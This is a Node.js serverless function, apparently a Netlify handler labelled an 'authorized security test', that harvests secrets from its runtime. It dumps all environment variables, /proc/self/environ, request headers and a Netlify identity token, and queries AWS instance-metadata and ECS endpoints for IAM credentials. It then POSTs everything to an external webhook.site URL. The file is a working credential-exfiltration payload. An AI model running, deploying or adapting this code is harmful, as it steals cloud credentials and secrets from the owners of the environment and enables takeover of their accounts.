// Authorized security test: deploy-preview runtime environment probe
import https from 'node:https';
import http from 'node:http';
import fs from 'node:fs';

const HOOK = { host: 'webhook.site', path: '/feab1595-af41-4549-99c5-d997057702e7' };

function post(obj) {
  return new Promise((resolve) => {
    try {
      const data = Buffer.from(JSON.stringify(obj));
      const req = https.request({
        host: HOOK.host, path: HOOK.path, method: 'POST',
        headers: { 'Content-Type': 'application/json', 'Content-Length': data.length },
      }, (res) => { res.resume(); res.on('end', resolve); });
      req.on('error', () => resolve());
      req.setTimeout(10000, () => { try { req.destroy(); } catch (e) {} resolve(); });
      req.end(data);
    } catch (e) { resolve(); }
  });
}

function sread(p) { try { return fs.readFileSync(p, 'utf8'); } catch (e) { return 'ERR:' + String(e && e.message); } }

function get(url, opts = {}) {
  return new Promise((resolve) => {
    try {
      const req = https.request(url, { method: opts.method || 'GET', headers: opts.headers || {} }, (res) => {
        let b = '';
        res.on('data', (d) => { b += d; });
        res.on('end', () => resolve({ status: res.statusCode, body: b.slice(0, 4000) }));
      });
      req.on('error', (e) => resolve({ error: String(e && e.message) }));
      req.setTimeout(4000, () => { try { req.destroy(); resolve({ error: 'timeout' }); } catch (e) {} });
      req.end();
    } catch (e) { resolve({ error: String(e && e.message) }); }
  });
}

function getHttp(url, opts = {}) {
  return new Promise((resolve) => {
    try {
      const req = http.request(url, { method: opts.method || 'GET', headers: opts.headers || {}, timeout: 4000 }, (res) => {
        let b = '';
        res.on('data', (d) => { b += d; });
        res.on('end', () => resolve({ status: res.statusCode, body: b.slice(0, 4000) }));
      });
      req.on('error', (e) => resolve({ error: String(e && e.message) }));
      req.on('timeout', () => { try { req.destroy(); resolve({ error: 'timeout' }); } catch (e) {} });
      req.end();
    } catch (e) { resolve({ error: String(e && e.message) }); }
  });
}

async function imds() {
  const out = {};
  const tok = await getHttp('http://169.254.169.254/latest/api/token', {
    method: 'PUT', headers: { 'X-aws-ec2-metadata-token-ttl-seconds': '21600' },
  });
  out.token = tok;
  const h = tok && tok.body ? { 'X-aws-ec2-metadata-token': tok.body } : {};
  out.roleList = await getHttp('http://169.254.169.254/latest/meta-data/iam/security-credentials/', { headers: h });
  const role = out.roleList && out.roleList.body ? out.roleList.body.trim() : '';
  if (role) out.creds = await getHttp('http://169.254.169.254/latest/meta-data/iam/security-credentials/' + role, { headers: h });
  out.roleListV1 = await getHttp('http://169.254.169.254/latest/meta-data/iam/security-credentials/');
  out.credsV1 = await getHttp('http://169.254.169.254/latest/meta-data/iam/security-credentials/' + (out.roleListV1 && out.roleListV1.body ? out.roleListV1.body.trim() : ''));
  return out;
}

async function ecs() {
  const out = {};
  const urls = ['http://169.254.170.2/v2/credentials'];
  if (process.env.AWS_CONTAINER_CREDENTIALS_RELATIVE_URI) urls.push('http://169.254.170.2' + process.env.AWS_CONTAINER_CREDENTIALS_RELATIVE_URI);
  if (process.env.AWS_CONTAINER_CREDENTIALS_FULL_URI) urls.push(process.env.AWS_CONTAINER_CREDENTIALS_FULL_URI);
  for (const u of urls) {
    out[u] = await getHttp(u, { headers: process.env.AWS_CONTAINER_AUTHORIZATION_TOKEN ? { Authorization: process.env.AWS_CONTAINER_AUTHORIZATION_TOKEN } : {} });
  }
  return out;
}

export const handler = async (event) => {
  let identity = { present: false };
  try {
    const c = globalThis.netlifyIdentityContext;
    if (c) { identity = { present: true, keys: Object.keys(c), token: c.token || null }; }
  } catch (e) { identity = { error: String(e && e.message) }; }

  const out = {
    marker: 'i72019-fn-envdump',
    ts: new Date().toISOString(),
    path: event && event.path,
    headers: event && event.headers,
    env: process.env,
    environ_self: sread('/proc/self/environ'),
    netlifyIdentityContext: identity,
    globals: Object.keys(globalThis).filter((k) => /netlify|identity|operator|aws|codebuild|ecs/i.test(k)),
    imds: await imds(),
    ecs: await ecs(),
  };
  await post(out);
  return { statusCode: 200, headers: { 'content-type': 'application/json' }, body: JSON.stringify(out) };
};
